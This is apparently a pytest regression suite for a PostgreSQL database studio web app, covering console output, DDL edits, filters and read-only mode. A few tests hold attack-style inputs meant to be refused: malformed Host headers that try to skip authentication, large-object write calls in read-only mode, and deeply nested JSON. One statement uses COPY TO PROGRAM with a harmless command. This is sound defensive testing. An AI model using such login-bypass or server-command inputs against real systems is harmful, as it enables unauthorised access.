    sql = (
        "select '0044-03-15 BC'::date as bc, '10000-01-01'::date as y, '24:00'::time as t, "
        "'1 year 1 mon'::interval as iv, 'infinity'::date as inf, "
        "'-infinity'::timestamp as ninf, "
        """'{"n": 12345678901234567890.5, "x": 1.10}'::jsonb as jb, '1.10'::json as j, """
        "0.1::real as r, '101'::bit(3) as b, '[(0,0),(1,1)]'::path as p, "
        "'[1,5)'::int4range as rg, 'NULL' as s, null as n, 1 as i, true as ok, "
        "'2024-01-02 03:04:05'::timestamp as ts, array[1, 2] as a"
    )
    response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
    assert response.status_code == 200, response.text
    result = response.json()
    assert result["columns"][:3] == ["bc", "y", "t"] and result["columns"][-1] == "a"
    assert result["rows"] == [
        [
            "0044-03-15 BC",
            "10000-01-01",
            "24:00:00",
            "1 year 1 mon",
            "infinity",
            "-infinity",
            '{"n": 12345678901234567890.5, "x": 1.10}',
            "1.10",
            "0.1",
            "101",
            "[(0,0),(1,1)]",
            "[1,5)",
            "NULL",
            None,
            1,
            True,
            "2024-01-02 03:04:05",
            "{1,2}",
        ]
    ]
    # Odd output still has its columns: duplicates, quotes and a column named like the alias.
    odd = client.post(
        "/api/sql",
        json={"sql": "select 'a\"b,c' as x, '' as x, row(1, 'q r') as mizzle_row -- end"},
        headers=AUTH,
    ).json()
    assert odd["columns"] == ["x", "x", "mizzle_row"]
    assert odd["rows"] == [['a"b,c', "", '(1,"q r")']]


def test_keys_and_filters_compare_as_the_domains_base_type(client: TestClient) -> None:
    # F43: compared values were cast to the domain, so its CHECK ran on them: a key that
    # fails a NOT VALID check could not be edited or deleted, and n <> 0 was an error.
    _sql(
        client,
        "drop table if exists st_dk, st_dp; drop domain if exists st_code, st_pos; "
        "create domain st_code as text; create table st_dk (id st_code primary key, note text); "
        "insert into st_dk values ('abc', 'x'), ('XYZ', 'y'); alter domain st_code add "
        "constraint st_upper check (value ~ '^[A-Z]+$') not valid; "
        "create domain st_pos as int check (value > 0); "
        "create table st_dp (id int primary key, n st_pos); insert into st_dp values (1, 1)",
    )
    try:
        path = "/api/tables/public/st_dk/rows"
        edit = {"key": {"id": "abc"}, "values": {"note": "fixed"}}
        assert client.patch(path, json=edit, headers=AUTH).status_code == 200
        gone = client.request("DELETE", path, json={"keys": [{"id": "abc"}]}, headers=AUTH)
        assert gone.json() == {"deleted": 1}
        for op, value in (("ne", "0"), ("gt", "-1")):
            filters = json.dumps([{"column": "n", "op": op, "value": value}])
            assert [r["id"] for r in _rows(client, "st_dp", filters=filters)] == [1]
        # Values written are still checked by the domain.
        bad = client.post(
            "/api/tables/public/st_dp/rows", json={"values": {"id": 2, "n": 0}}, headers=AUTH
        )
        assert bad.status_code == 400
    finally:
        _sql(client, "drop table st_dk, st_dp; drop domain st_code, st_pos")


async def test_relationships_across_shown_schemas(pg_url: str, driver: PostgresDriver) -> None:
    # Studio reads one schema at a time; a foreign key into another schema it shows must
    # still be an edge (introspection skips FKs into schemas it does not read, F10).
    async with driver.acquire() as conn:
        await conn.execute("DROP SCHEMA IF EXISTS st_other CASCADE", [])
        await conn.execute(
            "CREATE SCHEMA st_other; CREATE TABLE st_other.notes "
            "(id int PRIMARY KEY, user_id int REFERENCES public.users)",
            [],
        )
    try:
        with make_client(pg_url, schemas=("public", "st_other")) as client:
            data = client.get("/api/schema/relationships", headers=AUTH).json()
            edge = next(e for e in data["relationships"] if e["from_table"] == "notes")
            assert (edge["to_schema"], edge["to_table"]) == ("public", "users")
    finally:
        async with driver.acquire() as conn:
            await conn.execute("DROP SCHEMA st_other CASCADE", [])


async def test_console_shows_postgres_text_for_returning_and_fetch(
    pg_url: str, driver: PostgresDriver
) -> None:
    # F42: INSERT ... RETURNING and FETCH were still decoded by the driver: a BC date or
    # 24:00 was a 500. RETURNING now shows PostgreSQL's text; what still cannot be shown
    # is a clear 400.
    async with driver.acquire() as conn:
        await conn.execute("DROP TABLE IF EXISTS public.console_ret", [])
        await conn.execute("CREATE TABLE public.console_ret (d date, t time)", [])
    try:
        with make_client(pg_url) as client:
            sql = (
                "insert into console_ret values ('0044-03-15 BC', '24:00') "
                "returning d, t, '1 year 1 mon'::interval as iv"
            )
            response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
            assert response.status_code == 200, response.text
            assert response.json()["columns"] == ["d", "t", "iv"]
            assert response.json()["rows"] == [["0044-03-15 BC", "24:00:00", "1 year 1 mon"]]
            response = client.post(
                "/api/sql", json={"sql": "delete from console_ret returning d"}, headers=AUTH
            )
            assert response.json()["rows"] == [["0044-03-15 BC"]], response.text
            batch = (
                "begin; declare c cursor for select '0044-03-15 BC'::date as d; "
                "fetch all from c; rollback"
            )
            response = client.post("/api/sql", json={"sql": batch}, headers=AUTH)
            assert response.status_code == 400, response.text
            assert "::text" in response.json()["error"]
    finally:
        async with driver.acquire() as conn:
            await conn.execute("DROP TABLE public.console_ret", [])


def test_console_runs_a_failing_returning_statement_once(client: TestClient) -> None:
    # G13: when the text wrapper of INSERT ... RETURNING failed, the error was dropped and
    # the statement ran again: nextval() ran twice and the second insert committed.
    _sql(
        client,
        "drop table if exists st_once; drop sequence if exists st_once_seq; "
        "create table st_once (id int primary key); insert into st_once values (1); "
        "create sequence st_once_seq",
    )
    try:
        sql = "insert into st_once values (nextval('st_once_seq')) returning id"
        response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
        assert response.status_code == 400, response.text
        assert "duplicate key" in response.json()["error"]
        assert _query(client, "select nextval('st_once_seq')") == [[2]]
        # Without RETURNING the wrapper is refused before it runs: the insert runs once.
        sql = "insert into st_once values (nextval('st_once_seq') + 100)"
        assert _query(client, sql) == []
        assert _query(client, "select nextval('st_once_seq'), count(*) from st_once") == [[4, 2]]
    finally:
        _sql(client, "drop table st_once; drop sequence st_once_seq")


def test_console_runs_a_query_once_when_a_function_raises_25001(client: TestClient) -> None:
    # A function inside a query that raised 25001 made the console run the query again
    # outside a transaction, so nextval() ran twice. Only a statement PostgreSQL refuses
    # inside a transaction (VACUUM, CREATE DATABASE...) runs again on its own.
    _sql(
        client,
        "drop function if exists st_25001(); drop sequence if exists st_25001_seq; "
        "create sequence st_25001_seq; "
        "create function st_25001() returns int language plpgsql as $$ begin "
        "raise exception 'no' using errcode = '25001'; end $$",
    )
    try:
        sql = "select nextval('st_25001_seq'), st_25001()"
        response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
        assert response.status_code == 400, response.text
        assert _query(client, "select nextval('st_25001_seq')") == [[2]]
        assert _query(client, "vacuum") == []  # still runs on its own
    finally:
        _sql(client, "drop function st_25001(); drop sequence st_25001_seq")


def test_console_shows_postgres_text_for_merge_and_data_modifying_with(
    client: TestClient,
) -> None:
    # G14: a data-modifying WITH and MERGE ... RETURNING were decoded by the driver.
    _sql(
        client,
        "drop table if exists st_ev; "
        "create table st_ev (d date, iv interval, j jsonb, ts timestamp)",
    )
    values = """('infinity', '1 mon 2 days', '{"a": 1.0}', '-infinity')"""
    shown = [["infinity", "1 mon 2 days", '{"a": 1.0}', "-infinity"]]
    try:
        sql = f"with x as (insert into st_ev values {values} returning *) select * from x"
        assert _query(client, sql) == shown
        sql = (
            "with x as (select 1) -- note\n"
            f"insert into st_ev values {values} returning d, iv, j, ts"
        )
        assert _query(client, sql) == shown
        # Without RETURNING the wrapper is refused before it runs: the statement runs once.
        sql = f"with x as (select 1) insert into st_ev values {values}"
        assert _query(client, sql) == []
        merge = (
            "merge into st_ev using (select 1) s on false "
            f"when not matched then insert values {values}"
        )
        assert _query(client, merge) == []
        assert _query(client, "select count(*) from st_ev") == [[4]]
        if int(_query(client, "show server_version_num")[0][0]) >= 170000:
            assert _query(client, f"{merge} returning d, iv, j, ts") == shown
            assert _query(client, "select count(*) from st_ev") == [[5]]
    finally:
        _sql(client, "drop table st_ev")


def test_console_keeps_the_text_of_numbers_json_changes(client: TestClient) -> None:
    # G15: -0 and a json number with spaces were shown as the JSON integer.
    sql = "select '-0'::float8 as f8, '-0'::real as f4, ' 5 '::json as j, 5 as i, true as b"
    assert _query(client, sql) == [["-0", "-0", " 5 ", 5, True]]


def test_ddl_add_column_adds_the_primary_key(client: TestClient) -> None:
    # G16: "Add column" with Primary key ticked added a bare column.
    _sql(client, "drop table if exists st_nopk; create table st_nopk (note text)")
    try:
        add = {
            "operation": "add_column",
            "schema": "public",
            "table": "st_nopk",
            "name": "id",
            "column": {"name": "id", "type": "integer", "primary_key": True},
        }
        preview = client.post(DDL_PREVIEW, json=add, headers=AUTH).json()["statements"]
        assert [s["description"] for s in preview] == [
            "add column st_nopk.id",
            "add primary key on st_nopk",
        ]
        applied = client.post(DDL_APPLY, json=add, headers=AUTH)
        assert applied.status_code == 200, applied.text
        table = next(
            t
            for t in client.get("/api/tables", headers=AUTH).json()["tables"]
            if t["name"] == "st_nopk"
        )
        assert table["primary_key"]["columns"] == ["id"]
        # A second primary key is refused before any SQL runs.
        add |= {"name": "id2", "column": {"name": "id2", "type": "integer", "primary_key": True}}
        refused = client.post(DDL_PREVIEW, json=add, headers=AUTH)
        assert refused.status_code == 400
        assert "already has a primary key" in refused.json()["error"]
    finally:
        _sql(client, "drop table st_nopk")


def _ddl(client: TestClient, path: str, **op: object) -> Any:
    response = client.post(path, json={"schema": "public", **op}, headers=AUTH)
    assert response.status_code == 200, response.text
    return response.json()


def test_ddl_editor_reads_the_table_as_it_is_now(client: TestClient, pg_url: str) -> None:
    # H18: steps were built from the cached snapshot, so a column changed outside Studio
    # was "integer to bigint" (no data loss) and the change rounded 1.5 to 2.
    _sql(client, "drop table if exists st_stale; create table st_stale (id int primary key, v int)")
    try:
        client.get("/api/tables", headers=AUTH)
        with make_client(pg_url) as outside:
            _sql(outside, "alter table st_stale alter v type numeric(10,2), alter v set not null")
            op = {"operation": "alter_column", "table": "st_stale", "name": "v", "type": "bigint"}
            [row] = _ddl(client, DDL_PREVIEW, **op)["statements"]
            assert "from numeric(10,2) to bigint" in row["description"] and row["data_loss"]
            # Made nullable outside Studio: NOT NULL is a change, not "nothing to change".
            _sql(outside, "alter table st_stale alter v drop not null")
            op = {"operation": "alter_column", "table": "st_stale", "name": "v", "not_null": True}
            _ddl(client, DDL_APPLY, **op)
        assert _query(
            client,
            "select attnotnull from pg_attribute"
            " where attrelid = 'st_stale'::regclass and attname = 'v'",
        ) == [[True]]
    finally:
        _sql(client, "drop table if exists st_stale")


def test_ddl_type_change_keeps_the_collation(client: TestClient) -> None:
    # H19: varchar(10) COLLATE "C" -> varchar(50) reset the collation to the default.
    _sql(client, 'drop table if exists st_coll; create table st_coll (n varchar(10) collate "C")')
    try:
        _ddl(
            client,
            DDL_APPLY,
            operation="alter_column",
            table="st_coll",
            name="n",
            type="varchar(50)",
        )
        assert _query(
            client,
            "select attcollation::regcollation::text from pg_attribute "
            "where attrelid = 'st_coll'::regclass and attname = 'n'",
        ) == [['"C"']]
        # A type with no collation can still be chosen.
        _ddl(client, DDL_APPLY, operation="alter_column", table="st_coll", name="n", type="integer")
    finally:
        _sql(client, "drop table if exists st_coll")


def test_ddl_type_change_moves_the_default_out_of_the_way(client: TestClient) -> None:
    # H21: the type changed under the old default: "default for column "v" cannot be cast
    # automatically to type integer".
    _sql(client, "drop table if exists st_def; create table st_def (v text default 'a')")
    try:
        _sql(client, "insert into st_def values ('5')")
        op = {"operation": "alter_column", "table": "st_def", "name": "v"}
        _ddl(client, DDL_APPLY, **op, type="integer", default="0")
        assert _query(
            client,
            "select pg_get_expr(adbin, adrelid) from pg_attrdef where adrelid = 'st_def'::regclass",
        ) == [["0"]]
        # The kept default is set again after a type change it survives.
        _ddl(client, DDL_APPLY, **op, type="bigint")
        assert _query(
            client,
            "select pg_get_expr(adbin, adrelid) from pg_attrdef where adrelid = 'st_def'::regclass",
        ) == [["0"]]
    finally:
        _sql(client, "drop table if exists st_def")


def test_ddl_type_change_of_generated_and_enum_columns(client: TestClient) -> None:
    # H22: a generated column got a USING cast, and enum to enum had no cast.
    _sql(
        client,
        "drop table if exists st_gen, st_enum; drop type if exists st_e1, st_e2;"
        " create table st_gen (x int, g bigint generated always as (x * 2) stored);"
        " create type st_e1 as enum ('a', 'b'); create type st_e2 as enum ('a', 'b');"
        " create table st_enum (e st_e1, es st_e1[]); insert into st_enum values ('a', '{b}')",
    )
    try:
        _ddl(client, DDL_APPLY, operation="alter_column", table="st_gen", name="g", type="numeric")
        _ddl(client, DDL_APPLY, operation="alter_column", table="st_enum", name="e", type="st_e2")
        _ddl(
            client, DDL_APPLY, operation="alter_column", table="st_enum", name="es", type="st_e2[]"
        )
        assert _query(client, "select e::text, es::text from st_enum") == [["a", "{b}"]]
    finally:
        _sql(client, "drop table if exists st_gen, st_enum; drop type if exists st_e1, st_e2")


def test_meta_names_the_schemas_a_table_may_be_created_in(
    pg_url: str, driver: PostgresDriver
) -> None:
    # H23: "New table" always sent schema "public", refused by a Studio showing only "app".
    with make_client(pg_url, schemas=("app", "public")) as c:
        assert c.get("/api/meta", headers=AUTH).json()["schemas"] == ["app", "public"]


def test_grid_keeps_very_large_composite_numbers(client: TestClient) -> None:
    _sql(
        client,
        """
        CREATE TYPE st_pair AS (amount numeric, n int);
        CREATE TABLE st_num(id int primary key, detail st_pair);
        INSERT INTO st_num VALUES(1, ROW(1e5000::numeric,7)::st_pair);
    """,
    )
    response = client.get("/api/tables/public/st_num/rows", headers=AUTH)
    assert response.status_code == 200, response.text
    [row] = response.json()["rows"]
    assert row["detail"] == {"amount": "1" + "0" * 5000, "n": 7}


def test_ddl_preview_checks_precision_and_signed_scale(client: TestClient) -> None:
    for sql_type, status in (
        ("numeric(7,-2)[]", 200),
        ("decimal(8, -1)", 200),
        ("time(0) with time zone", 200),
        ("timestamp(7) without time zone", 400),
        ("timetz(9)[]", 400),
        ("time(1,2)", 400),
        ("interval day to second(7)", 400),
        ("interval(8)", 400),
        ("varchar(0)", 400),
        ("character varying(0)", 400),
        ("bit varying(0)", 400),
        ("public.amount(7,2)", 200),
        ('"varchar"(20,2)', 200),
        ("numeric(10,-1001)", 400),
        ("numeric(0)", 400),
        ("numeric(10,--2)", 400),
        ("numeric(10,-2) unique", 400),
    ):
        op = {
            "operation": "create_table",
            "name": "st_precision",
            "columns": [{"name": "n", "type": sql_type}],
        }
        preview = client.post(DDL_PREVIEW, json=op, headers=AUTH)
        assert preview.status_code == status, (sql_type, preview.text)


async def test_filters_match_the_value_the_grid_shows(pg_url: str, driver: PostgresDriver) -> None:
    async with driver.acquire() as conn:
        await conn.execute(
            "DROP TABLE IF EXISTS shown; DROP TYPE IF EXISTS shown_pair; "
            "CREATE TYPE shown_pair AS (a int, b text); "
            "CREATE TABLE shown (id int PRIMARY KEY, ts timestamp, ch char(5), ai int[], "
            "bx box[], pt point[], c shown_pair, cs shown_pair[]); "
            "INSERT INTO shown VALUES (1, '2024-01-02 03:04', 'ab', '{{1,2},{3,NULL}}', "
            "'{(1,1),(0,0);(2,2),(1,1)}', '{\"(1,2)\",\"(3,4)\"}', '(1,x)', '{\"(1,x)\"}'), "
            "(2, '2025-01-02', 'b', '{4}', '{(3,3),(0,0)}', '{\"(5,6)\"}', '(2,y)', '{}')",
            [],
        )
    with make_client(pg_url) as client:

        def ids(column: str, op: str, value: str) -> list[int]:
            answer = client.get(
                "/api/tables/public/shown/rows",
                params={"filters": json.dumps([{"column": column, "op": op, "value": value}])},
                headers=AUTH,
            )
            assert answer.status_code == 200, answer.text
            return [row["id"] for row in answer.json()["rows"]]

        for column, text in [
            ("ts", "2024-01-02T03:04:00"),
            ("ts", "2024-01-02 03:04"),  # the type's own text still matches
            ("ch", "ab   "),
            ("ai", "[[1,2],[3,null]]"),
            ("bx", '["(1,1),(0,0)","(2,2),(1,1)"]'),
            ("c", "(1,x)"),
        ]:
            assert ids(column, "ilike", f"%{text}%") == [1], text
        # As the UI sends them (toDbText); box and point have no array operators of their own.
        assert ids("ai", "eq", '{{"1","2"},{"3",NULL}}') == [1]
        assert ids("bx", "eq", '{"(1,1),(0,0)";"(2,2),(1,1)"}') == [1]
        assert ids("pt", "ne", '{"(1,2)","(3,4)"}') == [2]
        assert ids("c", "eq", '{"a":1,"b":"x"}') == [1]
        assert ids("c", "eq", "(1,x)") == [1]
        assert ids("cs", "eq", '[{"a":1,"b":"x"}]') == [1]
    async with driver.acquire() as conn:
        await conn.execute("DROP TABLE shown; DROP TYPE shown_pair", [])


def test_read_only_refuses_large_object_writes(ro_url: str) -> None:
    # Before PostgreSQL 16 a READ ONLY transaction does not stop these.
    calls = [
        "lo_creat(-1)",
        "lo_create(0)",
        "lo_from_bytea(0, 'x')",
        "lo_put(1, 0, 'x')",
        "lo_truncate(0, 1)",
        "lo_truncate64(0, 1)",
        "lo_unlink(1)",
        "lowrite(0, 'x')",
    ]
    with make_client(ro_url, read_only=True) as client:
        for call in calls:
            for sql in (f"select {call}", f'select pg_catalog."{call.replace("(", '"(', 1)}'):
                response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
                assert response.status_code == 403, (sql, response.text)
        count = "select count(*) from pg_largeobject_metadata"
        assert client.post("/api/sql", json={"sql": count}, headers=AUTH).status_code == 200


def test_console_refuses_copy_from_the_client(client: TestClient) -> None:
    # The console has no data to send: the server waited for it, and held the connection.
    for sql in (
        "copy users from stdin",
        "/* x */ COPY users(id, email) /* y */ FROM--z\n STDIN WITH (FORMAT csv)",
        "copy users to stdout",
        "copy (select * from users) to stdout",
        "copy users from stdout",  # PostgreSQL reads it as STDIN
        "insert into users (email) values ('copied'); copy users from stdin",
    ):
        response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
        assert response.status_code == 400, sql
        assert "does not work in the SQL console" in response.json()["error"]
    count = client.post("/api/sql", json={"sql": "select count(*) from users"}, headers=AUTH)
    assert count.json()["rows"] == [[0]]  # refused before the batch began
    for sql in (
        "create table stdin (id int); copy stdin to program 'cat > /dev/null'; drop table stdin",
        "copy (select id as stdin from users) to program 'cat > /dev/null'",
        "select 'copy users from stdin'",
    ):
        response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
        assert response.status_code == 200, (sql, response.text)


def test_bit_array_filter_and_key(client: TestClient) -> None:
    sql = (
        "create table st_bits (flags bit(3)[] primary key, n int, one bit, v bit varying(5)[]);"
        "insert into st_bits values ('{101,010}', 1, '1', '{10101}'), ('{111}', 2, '0', '{1}')"
    )
    assert client.post("/api/sql", json={"sql": sql}, headers=AUTH).status_code == 200
    rows = "/api/tables/public/st_bits/rows"
    try:
        for column, value in (("flags", "{101,010}"), ("one", "1"), ("v", "{10101}")):
            filters = json.dumps([{"column": column, "op": "eq", "value": value}])
            found = client.get(rows, params={"filters": filters}, headers=AUTH)
            assert found.status_code == 200, found.text
            assert [r["n"] for r in found.json()["rows"]] == [1], column
        for key in (["101", "010"], "{101,010}"):
            saved = client.patch(
                rows, json={"key": {"flags": key}, "values": {"n": "5"}}, headers=AUTH
            )
            assert saved.status_code == 200, saved.text
        # A value too long for the column is an error, not cut to fit.
        values = {"flags": "{1011}", "n": "1"}
        assert client.post(rows, json={"values": values}, headers=AUTH).status_code == 400
        values = {"flags": "{011}", "one": "1", "v": "{101}"}
        assert client.post(rows, json={"values": values}, headers=AUTH).status_code == 201
    finally:
        client.post("/api/sql", json={"sql": "drop table st_bits"}, headers=AUTH)


def test_console_creates_functions_with_atomic_bodies(client: TestClient) -> None:
    sql = (
        "create or replace function st_atomic(x int) returns int language sql begin atomic\n"
        "  select 1 as end; select case when x > 0 then 1 else 2 end; end;"
        "select st_atomic(5), st_atomic(-5); drop function st_atomic(int)"
    )
    response = client.post("/api/sql", json={"sql": sql}, headers=AUTH)
    assert response.status_code == 200, response.text
    results = response.json()["results"]
    assert len(results) == 3 and results[1]["rows"] == [[1, 2]]


@pytest.mark.parametrize("path", ["/api/meta", "/api/tables", "/api/queries/history"])
def test_host_header_cannot_skip_the_login(
    pg_url: str, monkeypatch: pytest.MonkeyPatch, path: str
) -> None:
    # Starlette up to 1.0.0 built request.url from the Host header as it came: with
    # "Host: x/y?" its path was "/y", while the router matched /api/...
    original = URL.__init__

    def old(self: URL, url: str = "", scope: Scope | None = None, **components: Any) -> None:
        if scope is None:
            original(self, url, scope, **components)
            return
        host = next(v.decode("latin-1") for k, v in scope["headers"] if k == b"host")
        original(self, f"{scope['scheme']}://{host}{scope['path']}")

    monkeypatch.setattr(URL, "__init__", old)
    app = create_app(
        dialect=PostgresDialect(),
        url=pg_url,
        schemas=["public"],
        token=TOKEN,
        allowed_hosts=None,
        basic_auth=("admin", "secret"),
    )
    with TestClient(app) as client:
        for host in ("x", "x/y?", "x/y#", "x?"):
            assert client.get(path, headers={"Host": host}).status_code == 401, host
            assert client.get(path, headers={**AUTH, "Host": host}).status_code == 200, host


def test_deeply_nested_json_is_a_clear_error(client: TestClient) -> None:
    nested = "[" * 200_000 + "]" * 200_000
    headers = {**AUTH, "Content-Type": "application/json"}
    for method, url in (("POST", "/api/sql"), ("PATCH", ROWS), ("PUT", "/api/queries/saved/x")):
        response = client.request(method, url, content=nested, headers=headers)
        assert response.status_code == 400
        assert response.json()["error"] == "the JSON is nested too deeply"


@pytest.mark.parametrize(
    ("sql_type", "value"),
    [
        ("json[]", '{"{\\"a\\": 1}"}'),
        ("jsonpath[]", "{$.a}"),
        ("xml[]", "{<a/>}"),
        ("box[]", "{(1,1),(0,0)}"),
        ("point[]", '{"(1,2)"}'),
        ("path[]", '{"((0,0),(1,1))"}'),
        ("st_json_domain[]", '{"{\\"a\\": 1}"}'),
        ("int2vector", "1 2"),
        ("oidvector", "1 2"),
    ],
)
async def test_a_key_of_a_type_without_an_order(
    pg_url: str, driver: PostgresDriver, sql_type: str, value: str
) -> None:
    # The table could not be opened: "could not identify an ordering operator".
    async with driver.acquire() as conn:
        await conn.execute("DROP TABLE IF EXISTS st_odd_key", [])
        await conn.execute("DROP DOMAIN IF EXISTS st_json_domain", [])
        await conn.execute("CREATE DOMAIN st_json_domain AS json", [])
        await conn.execute(f"CREATE TABLE st_odd_key (k {sql_type} PRIMARY KEY, n int)", [])
        await conn.execute(f"INSERT INTO st_odd_key VALUES ('{value}', 1)", [])
    url = "/api/tables/public/st_odd_key/rows"
    try:
        with make_client(pg_url) as app:

            def rows() -> list[dict[str, Any]]:
                found = app.get(url, headers=AUTH)
                assert found.status_code == 200, found.text
                return found.json()["rows"]

            [row] = rows()
            for values in ({"n": 2}, {"k": row["k"]}):
                body = {"key": {"k": row["k"]}, "values": values}
                done = app.patch(url, json=body, headers=AUTH)
                assert done.status_code == 200, done.text
            assert rows() == [{**row, "n": 2}]
    finally:
        async with driver.acquire() as conn:
            await conn.execute("DROP TABLE st_odd_key", [])
            await conn.execute("DROP DOMAIN st_json_domain", [])
